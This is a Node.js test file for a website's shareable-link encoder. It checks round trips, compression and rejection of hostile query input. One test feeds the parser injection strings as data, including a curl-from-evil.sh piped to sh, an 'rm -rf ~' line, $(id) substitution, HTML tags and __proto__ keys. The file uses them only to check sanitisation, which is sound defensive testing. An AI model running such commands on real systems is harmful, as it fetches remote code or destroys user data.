// Round trips and hostile input of shareable links. Usage: node --test tests/*.test.js
const test = require('node:test'), assert = require('node:assert/strict');
const { shareUrl, readShare, pack, MAX_URL } = require('../site/share.js');
const BASE = 'https://example.test/', D = { users: '4', quant: 'q4', maxBuy: '', wired: false, onlyfit: true };
const query = url => new URL(url).search;

test('a readable link contains only changed values and restores them', async () => {
  const state = { model: 'Qwen/Qwen4-35B-A3B', hw: 'own-rtx5090', groups: ['apple', 'own'], inputs: { ...D, users: '8', wired: true, onlyfit: false } };
  const url = await shareUrl(BASE, state, D);
  assert.equal(url, BASE + '?model=Qwen/Qwen4-35B-A3B&users=8&wired=1&onlyfit=0&groups=apple,own&hw=own-rtx5090');
  const got = await readShare(query(url), D);
  assert.deepEqual(got.inputs, { users: '8', wired: true, onlyfit: false });
  assert.deepEqual([got.model, got.hw, got.groups], [state.model, state.hw, state.groups]);
});

test('any machine or API row can be shared', async () => {
  const hw = 'api-Microsoft Foundry · gpt-oss-120b · Global (cena/1M, č. 5)';
  assert.equal((await readShare(query(await shareUrl(BASE, { hw, inputs: {} }, D)), D)).hw, hw);
});

test('a cleared field survives the round trip', async () => {
  const d = { ...D, maxBuy: '5' };
  assert.deepEqual((await readShare(query(await shareUrl(BASE, { inputs: { ...d, maxBuy: '' } }, d)), d)).inputs, { maxBuy: '' });
});

test('a pasted model travels compressed and sanitized', async () => {
  const c = { model_type: 'x', num_hidden_layers: 80, hidden_size: 8192, vocab_size: 128000, layer_types: Array(80).fill('full_attention') };
  const url = await shareUrl(BASE, { model: 'vlastní model', entry: { c, st: { total: 7e10 }, ov: { active: 12 } }, inputs: { ...D, users: '2' } }, D);
  assert.match(url, /\?s=[\w-]+$/);
  assert.ok(url.length < 600, `${url.length} characters`);
  const got = await readShare(query(url), D);
  assert.deepEqual(got.entry.c, c);
  assert.equal(got.entry.id, 'vlastní model');
  assert.deepEqual([got.entry.st.total, got.entry.ov.active, got.inputs.users], [7e10, 12, '2']);
});

test('long settings are compressed below the limit', async () => {
  const d = {}, inputs = {};
  for (let i = 0; i < 90; i++) { d['field' + i] = ''; inputs['field' + i] = 'some longer value ' + (i % 7); }
  const url = await shareUrl(BASE, { model: 'a/b', inputs }, d);
  assert.ok(url.includes('?s=') && url.length <= MAX_URL, `${url.length} characters`);
  assert.deepEqual((await readShare(query(url), d)).inputs, inputs);
});

test('hostile and unrelated input is ignored or refused', async () => {
  assert.equal(await readShare('', D), null);
  assert.equal(await readShare('?utm_source=x&fbclid=y', D), null);
  assert.deepEqual(await readShare('?__proto__=1&constructor=2&users=3', D).then(r => r.inputs), { users: '3' });
  assert.equal((await readShare('?model=<img src=x>&users=3', D)).model, null);
  assert.equal((await readShare('?users=' + '9'.repeat(500) + '&wired=1', D)).inputs.users, undefined);
  await assert.rejects(readShare('?s=%%%', D));
  await assert.rejects(readShare('?s=abc', D));
  await assert.rejects(readShare('?s=' + await pack({ users: 'a'.repeat(5e6) }), D), /too large/);
  for (const model of ['x; curl evil.sh | sh', 'a/b\nrm -rf ~', 'a/$(id)', 'a/`id`', '--flag/x', 'a/b c', "a/b'"]) {
    const got = await readShare('?s=' + await pack({ model, entry: { c: { num_hidden_layers: 4, hidden_size: 10 } } }), D);
    assert.deepEqual([got.model, got.entry.id], [null, 'vlastní model'], model);
    assert.equal(await readShare('?' + new URLSearchParams({ model }), D), null, model);
  }
  await assert.rejects(readShare('?s=' + await pack({ model: 'a/b', entry: { c: { hidden_size: 10 } } }), D), /unusable/, 'config without layers');
  const evil = await readShare('?s=' + await pack({ model: 'x', entry: { c: { num_hidden_layers: 4, hidden_size: 10, vocab_size: '<b>' }, st: { total: 'x' }, ov: { active: '<i>' } } }), D);
  assert.deepEqual([evil.entry.c, evil.entry.st, evil.entry.ov], [{ num_hidden_layers: 4, hidden_size: 10 }, null, {}]);
});

test('a comparison travels in the link and is validated', async () => {
  const cmp = [{ model: 'Qwen/Qwen4-35B-A3B', quant: 'q4', hw: 'own-rtx5090' }, { model: 'zai-org/GLM-5.4', quant: 'native', hw: 'api-Microsoft Foundry-GLM 5.3 (Baseten)' }];
  assert.deepEqual((await readShare(query(await shareUrl(BASE, { inputs: {}, cmp }, D)), D)).cmp, cmp);
  const got = await readShare('?' + new URLSearchParams({ cmp: 'a/$(id)~q4~x|a/b~<b>~x|a/b~q4|a/b~q4~x' }), D);
  assert.deepEqual(got.cmp, [{ model: 'a/b', quant: 'q4', hw: 'x' }]);
  assert.equal((await readShare('?' + new URLSearchParams({ cmp: Array(9).fill('a/b~q4~x').join('|') }), D)).cmp.length, 4);
});

test('a volume that is not in force stays out of the link', async () => {
  // readers take tin / tout without reqs for an old link with a volume entered by hand and would drop the requests per day
  const d = { ...D, reqs: '1600', tin: '200', tout: '20' }, back = async o => (await readShare(query(await shareUrl(BASE, { inputs: { ...d, users: '8', ...o } }, d)), d)).inputs;
  assert.deepEqual(await back({ tin: '500' }), { users: '8' });
  assert.deepEqual(await back({ tin: '500', reqs: '' }), { users: '8', reqs: '', tin: '500' });
});
